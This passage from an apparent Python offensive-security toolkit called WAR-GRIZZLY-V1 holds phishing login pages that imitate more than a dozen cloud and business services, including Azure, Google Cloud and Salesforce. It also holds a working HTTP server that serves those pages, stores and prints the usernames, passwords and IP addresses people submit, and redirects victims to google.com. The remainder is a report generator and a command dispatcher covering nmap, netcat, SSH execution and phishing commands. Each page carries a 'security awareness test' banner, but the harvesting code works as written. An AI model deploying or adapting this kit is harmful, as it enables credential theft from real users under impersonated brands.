<html><head><title>Azure Portal</title>
<style>body{font-family:'Segoe UI',Arial;background:#0078d4;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0078d4;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0078d4;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Microsoft Azure</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _gcp_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Google Cloud Platform</title>
<style>body{font-family:'Google Sans',Roboto,Arial;background:#4285f4;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#4285f4;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#4285f4;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Google Cloud</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _oracle_cloud_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Oracle Cloud</title>
<style>body{font-family:Arial;background:#c74634;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#c74634;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#c74634;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Oracle Cloud</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _ibm_cloud_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>IBM Cloud</title>
<style>body{font-family:'IBM Plex Sans',Arial;background:#054ada;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#054ada;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#054ada;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">IBM Cloud</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _alibaba_cloud_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Alibaba Cloud</title>
<style>body{font-family:Arial;background:#ff6a00;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff6a00;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff6a00;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Alibaba Cloud</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    # Enterprise software templates
    def _salesforce_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Salesforce</title>
<style>body{font-family:Arial;background:#00a1e0;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#00a1e0;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#00a1e0;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">salesforce</div>
<form method="POST"><input type="text" name="username" placeholder="Username" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _hubspot_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>HubSpot</title>
<style>body{font-family:Arial;background:#ff7a59;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff7a59;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff7a59;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">HubSpot</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _zendesk_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Zendesk</title>
<style>body{font-family:Arial;background:#03363d;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#03363d;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#03363d;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">zendesk</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _jira_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Jira</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#0052cc;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0052cc;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0052cc;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Jira</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _confluence_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Confluence</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#0052cc;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0052cc;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0052cc;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Confluence</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _trello_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Trello</title>
<style>body{font-family:Arial;background:#0079bf;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#0079bf;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#0079bf;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Trello</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _asana_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Asana</title>
<style>body{font-family:Arial;background:#f06a6a;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#f06a6a;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#f06a6a;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Asana</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _notion_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Notion</title>
<style>body{font-family:-apple-system,BlinkMacSystemFont;background:#000;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#000;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#000;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Notion</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Continue</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _airtable_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Airtable</title>
<style>body{font-family:Arial;background:#2d7ff9;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#2d7ff9;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#2d7ff9;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">Airtable</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def _monday_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Monday.com</title>
<style>body{font-family:Arial;background:#ff3d57;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:8px;padding:40px;width:350px}
.logo{color:#ff3d57;font-size:32px;text-align:center;margin-bottom:20px}
input{width:100%;padding:12px;margin:10px 0;border:1px solid #ddd;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:12px;background:#ff3d57;color:#fff;border:none;border-radius:4px;font-size:16px;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:10px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:4px}</style></head>
<body><div class="login-box"><div class="logo">monday.com</div>
<form method="POST"><input type="text" name="email" placeholder="Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Log In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def get_template(self, platform: str) -> str:
        """Get template for a specific platform"""
        return self.templates.get(platform.lower(), self._default_template())
    
    def _default_template(self) -> str:
        return """<!DOCTYPE html>
<html><head><title>Login</title>
<style>body{font-family:Arial;background:linear-gradient(135deg,#667eea 0%,#764ba2 100%);display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
.login-box{background:#fff;border-radius:10px;padding:40px;width:350px;box-shadow:0 10px 40px rgba(0,0,0,0.2)}
.logo{text-align:center;color:#764ba2;font-size:28px;margin-bottom:20px}
input{width:100%;padding:14px;margin:10px 0;border:1px solid #ddd;border-radius:8px;font-size:16px;box-sizing:border-box}
button{width:100%;padding:14px;background:linear-gradient(135deg,#667eea 0%,#764ba2 100%);color:#fff;border:none;border-radius:8px;font-size:16px;font-weight:bold;cursor:pointer;margin-top:10px}
.warning{margin-top:20px;padding:12px;background:#fff3cd;color:#856404;text-align:center;font-size:12px;border-radius:8px}</style></head>
<body><div class="login-box"><div class="logo">🔐 Secure Login</div>
<form method="POST"><input type="text" name="username" placeholder="Username or Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Sign In</button></form>
<div class="warning">⚠️ SECURITY AWARENESS TEST - Do not enter real credentials</div></div></body></html>"""
    
    def list_templates(self) -> List[str]:
        """List all available templates"""
        return sorted(self.templates.keys())
    
    def start_server(self, link_id: str, platform: str, port: int = 8080) -> bool:
        """Start phishing server"""
        self.link_id = link_id
        self.template = self.get_template(platform)
        self.port = port
        
        handler = self._create_handler()
        
        try:
            self.server = HTTPServer(("0.0.0.0", port), handler)
            thread = threading.Thread(target=self.server.serve_forever, daemon=True)
            thread.start()
            self.running = True
            return True
        except Exception as e:
            logger.error(f"Failed to start phishing server: {e}")
            return False
    
    def _create_handler(self):
        """Create HTTP handler for phishing"""
        engine = self
        
        class PhishingHandler(BaseHTTPRequestHandler):
            def log_message(self, format, *args):
                pass
            
            def do_GET(self):
                if self.path == '/' or self.path.startswith('/?'):
                    self.send_response(200)
                    self.send_header('Content-Type', 'text/html')
                    self.end_headers()
                    self.wfile.write(engine.template.encode())
                else:
                    self.send_response(404)
                    self.end_headers()
            
            def do_POST(self):
                try:
                    content_length = int(self.headers.get('Content-Length', 0))
                    post_data = self.rfile.read(content_length).decode('utf-8')
                    form_data = urllib.parse.parse_qs(post_data)
                    
                    username = form_data.get('email', form_data.get('username', form_data.get('user', [''])))[0]
                    password = form_data.get('password', [''])[0]
                    client_ip = self.client_address[0]
                    user_agent = self.headers.get('User-Agent', 'Unknown')
                    
                    # Log credential
                    if engine.db and engine.link_id:
                        engine.db.save_credential(
                            engine.link_id, username, password, client_ip, user_agent
                        )
                        print(f"\n{Colors.RED}🎣 CREDENTIALS CAPTURED!{Colors.RESET}")
                        print(f"  IP: {client_ip}")
                        print(f"  Username: {username}")
                        print(f"  Password: {password}")
                    
                    # Redirect to real site
                    self.send_response(302)
                    self.send_header('Location', 'https://www.google.com')
                    self.end_headers()
                except Exception as e:
                    logger.error(f"Error in POST: {e}")
        
        return PhishingHandler
    
    def stop_server(self):
        """Stop phishing server"""
        self.running = False
        if self.server:
            self.server.shutdown()
            self.server.server_close()
    
    def get_url(self) -> str:
        """Get server URL"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return f"http://{ip}:{self.port}"
        except:
            return f"http://127.0.0.1:{self.port}"

# =====================
# REPORT GENERATOR
# =====================
class ReportGenerator:
    """Generate comprehensive security reports"""
    
    def __init__(self, db: DatabaseManager):
        self.db = db
        self.reports_dir = REPORTS_DIR
    
    def generate_scan_report(self, target: str, scan_results: Dict, format: str = "txt") -> str:
        """Generate scan report"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"scan_report_{target}_{timestamp}.{format}"
        filepath = os.path.join(self.reports_dir, filename)
        
        if format == "txt":
            content = self._generate_text_report(target, scan_results)
        elif format == "json":
            content = json.dumps(scan_results, indent=2)
        elif format == "html":
            content = self._generate_html_report(target, scan_results)
        else:
            content = self._generate_text_report(target, scan_results)
        
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(content)
        
        # Save to database
        self.db.save_report(
            'scan',
            f'Scan Report for {target}',
            filepath,
            {'target': target, 'results': scan_results}
        )
        
        return filepath
    
    def _generate_text_report(self, target: str, results: Dict) -> str:
        """Generate text format report"""
        report = f"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                        WAR-GRIZZLY-V1 SECURITY REPORT                       ║
╠══════════════════════════════════════════════════════════════════════════════╣
║ Target: {target:<68}║
║ Date: {datetime.now().strftime("%Y-%m-%d %H:%M:%S"):<70}║
╚══════════════════════════════════════════════════════════════════════════════╝

EXECUTIVE SUMMARY
=================
"""
        
        if 'port_scan' in results:
            open_ports = [p for p in results['port_scan'] if p.get('state') == 'open']
            report += f"""
Total Ports Scanned: {len(results['port_scan'])}
Open Ports Found: {len(open_ports)}
"""
            
            if open_ports:
                report += "\nOPEN PORTS\n----------\n"
                for port in open_ports:
                    report += f"  • Port {port['port']}: {port.get('service', 'unknown')} ({port.get('state', 'unknown')})\n"
        
        if 'vulnerabilities' in results:
            report += f"\nVULNERABILITIES\n--------------\n"
            for vuln in results['vulnerabilities']:
                report += f"  ⚠️  {vuln}\n"
        
        if 'network_path' in results:
            report += f"\nNETWORK PATH ANALYSIS\n---------------------\n"
            path = results['network_path']
            report += f"Total Hops: {path.get('total_hops', 'unknown')}\n"
            
            for hop in path.get('hops', []):
                report += f"  Hop {hop.get('hop', '?')}: {hop.get('ip', 'unknown')}\n"
        
        report += f"""
RECOMMENDATIONS
===============
1. Close unnecessary open ports
2. Update all services to latest versions
3. Implement firewall rules
4. Enable logging and monitoring
5. Conduct regular security audits

Report generated by WAR-GRIZZLY-V1
"""
        
        return report
    
    def _generate_html_report(self, target: str, results: Dict) -> str:
        """Generate HTML format report"""
        open_ports = []
        if 'port_scan' in results:
            open_ports = [p for p in results['port_scan'] if p.get('state') == 'open']
        
        ports_html = ""
        for port in open_ports:
            ports_html += f"""
            <tr>
                <td>{port['port']}</td>
                <td>{port.get('service', 'unknown')}</td>
                <td><span class="badge open">Open</span></td>
                <td>{port.get('version', '')}</td>
            </tr>"""
        
        return f"""<!DOCTYPE html>
<html>
<head>
    <title>WAR-GRIZZLY-V1 Security Report - {target}</title>
    <style>
        body {{ font-family: 'Segoe UI', Arial, sans-serif; background: #1a1a2e; color: #eee; margin: 0; padding: 20px; }}
        .container {{ max-width: 1200px; margin: 0 auto; }}
        .header {{ background: linear-gradient(135deg, #8B0000, #1a1a2e); padding: 30px; border-radius: 10px; margin-bottom: 20px; }}
        .header h1 {{ margin: 0; color: #fff; }}
        .header p {{ color: #ccc; margin: 5px 0; }}
        .card {{ background: #16213e; border-radius: 10px; padding: 20px; margin-bottom: 20px; }}
        .card h2 {{ color: #e94560; margin-top: 0; border-bottom: 1px solid #333; padding-bottom: 10px; }}
        table {{ width: 100%; border-collapse: collapse; }}
        th, td {{ padding: 10px; text-align: left; border-bottom: 1px solid #333; }}
        th {{ color: #e94560; }}
        .badge {{ padding: 4px 8px; border-radius: 4px; font-size: 12px; }}
        .badge.open {{ background: #00b894; color: #fff; }}
        .badge.closed {{ background: #d63031; color: #fff; }}
        .warning {{ background: #fdcb6e; color: #000; padding: 10px; border-radius: 5px; margin: 10px 0; }}
        .footer {{ text-align: center; color: #666; margin-top: 40px; }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🛡️ WAR-GRIZZLY-V1</h1>
            <p>Security Assessment Report</p>
            <p><strong>Target:</strong> {target}</p>
            <p><strong>Date:</strong> {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}</p>
        </div>
        
        <div class="card">
            <h2>📊 Executive Summary</h2>
            <p>This report contains the results of a security assessment conducted against the target system.</p>
            <ul>
                <li>Total ports scanned: {len(results.get('port_scan', []))}</li>
                <li>Open ports found: {len(open_ports)}</li>
                <li>Vulnerabilities identified: {len(results.get('vulnerabilities', []))}</li>
            </ul>
        </div>
        
        <div class="card">
            <h2>🔓 Open Ports</h2>
            <table>
                <tr><th>Port</th><th>Service</th><th>State</th><th>Version</th></tr>
                {ports_html if ports_html else '<tr><td colspan="4">No open ports detected</td></tr>'}
            </table>
        </div>
        
        <div class="card">
            <h2>⚠️ Vulnerabilities</h2>
            {''.join(f'<div class="warning">⚠️ {v}</div>' for v in results.get('vulnerabilities', [])) or '<p>No vulnerabilities detected</p>'}
        </div>
        
        <div class="footer">
            <p>Generated by WAR-GRIZZLY-V1 v{VERSION}</p>
            <p>⚠️ This report is for authorized security testing only</p>
        </div>
    </div>
</body>
</html>"""
    
    def generate_threat_report(self, format: str = "txt") -> str:
        """Generate threat detection report"""
        threats = self.db.get_threats(100)
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        if format == "json":
            filepath = os.path.join(self.reports_dir, f"threat_report_{timestamp}.json")
            with open(filepath, 'w') as f:
                json.dump(threats, f, indent=2)
        else:
            filepath = os.path.join(self.reports_dir, f"threat_report_{timestamp}.txt")
            content = f"""
╔══════════════════════════════════════════════════════════════════════════════╗
║                        WAR-GRIZZLY-V1 THREAT REPORT                         ║
╠══════════════════════════════════════════════════════════════════════════════╣
║ Date: {datetime.now().strftime("%Y-%m-%d %H:%M:%S"):<70}║
╚══════════════════════════════════════════════════════════════════════════════╝

DETECTED THREATS
================
"""
            for threat in threats:
                content += f"""
[{threat.get('timestamp', 'unknown')}]
  Type: {threat.get('threat_type', 'unknown')}
  Source: {threat.get('source_ip', 'unknown')}
  Severity: {threat.get('severity', 'unknown')}
  Description: {threat.get('description', 'unknown')}
  Action Taken: {threat.get('action_taken', 'unknown')}
"""
            
            with open(filepath, 'w') as f:
                f.write(content)
        
        return filepath

# =====================
# COMMAND HANDLER
# =====================
class CommandHandler:
    """Unified command handler for all platforms"""
    
    def __init__(self, db: DatabaseManager, threat_engine: ThreatDetectionEngine,
                 path_analyzer: NetworkPathAnalyzer, port_scanner: PortScanner,
                 phishing_engine: PhishingEngine, report_gen: ReportGenerator):
        self.db = db
        self.threat_engine = threat_engine
        self.path_analyzer = path_analyzer
        self.port_scanner = port_scanner
        self.phishing_engine = phishing_engine
        self.report_gen = report_gen
        self.ssh_clients = {}
        self.active_traffic = {}
    
    def execute_command(self, command: str, source: str = "local") -> Dict[str, Any]:
        """Execute command and return result"""
        start_time = time.time()
        
        parts = command.strip().split()
        if not parts:
            return {'success': False, 'output': 'Empty command'}
        
        cmd = parts[0].lower()
        args = parts[1:]
        
        result = self._dispatch_command(cmd, args)
        execution_time = time.time() - start_time
        
        self.db.log_command(command, source, result.get('success', False), 
                           str(result.get('output', ''))[:5000], execution_time)
        
        result['execution_time'] = execution_time
        return result
    
    def _dispatch_command(self, cmd: str, args: List[str]) -> Dict[str, Any]:
        """Dispatch command to appropriate handler"""
        
        # Basic network commands
        if cmd in ['ping', 'ping6']:
            return self._cmd_ping(args)
        elif cmd == 'traceroute':
            return self._cmd_traceroute(args)
        elif cmd in ['nslookup', 'dig']:
            return self._cmd_dig(args)
        elif cmd == 'whois':
            return self._cmd_whois(args)
        
        # Nmap commands
        elif cmd == 'nmap':
            return self._cmd_nmap(args)
        
        # Curl commands
        elif cmd == 'curl':
            return self._cmd_curl(args)
        
        # Wget commands
        elif cmd == 'wget':
            return self._cmd_wget(args)
        
        # Netcat commands
        elif cmd in ['nc', 'netcat', 'ncat']:
            return self._cmd_netcat(args)
        
        # Netsh commands (Windows)
        elif cmd == 'netsh':
            return self._cmd_netsh(args)
        
        # SSH commands
        elif cmd == 'ssh':
            return self._cmd_ssh(args)
        elif cmd == 'ssh_connect':
            return self._cmd_ssh_connect(args)
        elif cmd == 'ssh_exec':
            return self._cmd_ssh_exec(args)
        elif cmd == 'ssh_list':
            return self._cmd_ssh_list()
        elif cmd == 'ssh_disconnect':
            return self._cmd_ssh_disconnect(args)
        
        # Port scanning
        elif cmd in ['scan', 'portscan', 'pscan']:
            return self._cmd_port_scan(args)
        elif cmd == 'scan_common':
            return self._cmd_scan_common(args)
        elif cmd == 'scan_full':
            return self._cmd_scan_full(args)
        elif cmd == 'scan_udp':
            return self._cmd_scan_udp(args)
        
        # Path analysis
        elif cmd in ['path', 'path_analysis', 'analyze_path']:
            return self._cmd_path_analysis(args)
        elif cmd == 'shortest_path':
            return self._cmd_shortest_path(args)
        
        # Phishing commands
        elif cmd.startswith('phish_'):
            platform = cmd.replace('phish_', '')
            return self._cmd_generate_phishing(platform, args)
        elif cmd == 'phish_list':
            return self._cmd_phish_list()
        elif cmd == 'phishing_start':
            return self._cmd_phishing_start(args)
        elif cmd == 'phishing_stop':
            return self._cmd_phishing_stop()
        elif cmd == 'phishing_status':
            return self._cmd_phishing_status()
        elif cmd == 'phishing_creds':
            return self._cmd_phishing_creds()
        
        # Threat detection
        elif cmd in ['threats', 'threat_log']:
            return self._cmd_threats(args)
        elif cmd == 'threat_summary':
            return self._cmd_threat_summary()
        elif cmd == 'analyze_traffic':
            return self._cmd_analyze_traffic(args)
        
        # Report generation
        elif cmd == 'report':
            return self._cmd_report(args)
        elif cmd == 'report_scan':
            return self._cmd_report_scan(args)
        elif cmd == 'report_threats':
            return self._cmd_report_threats(args)
        
        # System commands
        elif cmd == 'status':
            return self._cmd_status()
        elif cmd == 'help':
            return self._cmd_help()
        elif cmd == 'history':
            return self._cmd_history(args)
        elif cmd == 'clear':
            return {'success': True, 'output': ''}
        
        # Generic command
        else:
            return self._cmd_generic(' '.join([cmd] + args))
    
    # ========== PING COMMANDS ==========
    def _cmd_ping(self, args: List[str]) -> Dict[str, Any]:
        """Ping command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: ping <host> [count] [options]'}
        
        host = args[0]
        count = '4'
        size = '56'
        timeout = '5'
        
        # Parse arguments
        i = 1
        while i < len(args):
            if args[i] == '-c' and i + 1 < len(args):
                count = args[i + 1]
                i += 2
            elif args[i] == '-s' and i + 1 < len(args):
                size = args[i + 1]
                i += 2
            elif args[i] == '-W' and i + 1 < len(args):
                timeout = args[i + 1]
                i += 2
            elif args[i].isdigit():
                count = args[i]
                i += 1
            else:
                i += 1
        
        cmd = ['ping', '-c', count, '-s', size, '-W', timeout, host]
        return CommandExecutor.execute(cmd, timeout=int(timeout) * int(count) + 10)
    
    # ========== TRACEROUTE COMMANDS ==========
    def _cmd_traceroute(self, args: List[str]) -> Dict[str, Any]:
        """Traceroute command with all options"""
        if not args:
            return {'success': False, 'output': 'Usage: traceroute <host> [options]'}
        
        host = args[0]
        
        if platform.system().lower() == 'windows':
            cmd = ['tracert', '-d', '-w', '1000', host]
        else:
            cmd = ['traceroute', '-n', '-w', '2', host]
        
        return CommandExecutor.execute(cmd, timeout=120)
    
    # ========== DNS COMMANDS ==========
    def _cmd_dig(self, args: List[str]) -> Dict[str, Any]:
        """DNS lookup commands"""
        if not args:
            return {'success': False, 'output': 'Usage: dig <domain> [record_type]'}
        
        domain = args[0]
        record_type = args[1] if len(args) > 1 else 'A'
        
        if shutil.which('dig'):
            return CommandExecutor.execute(['dig', domain, record_type, '+short'], timeout=15)
        elif shutil.which('nslookup'):
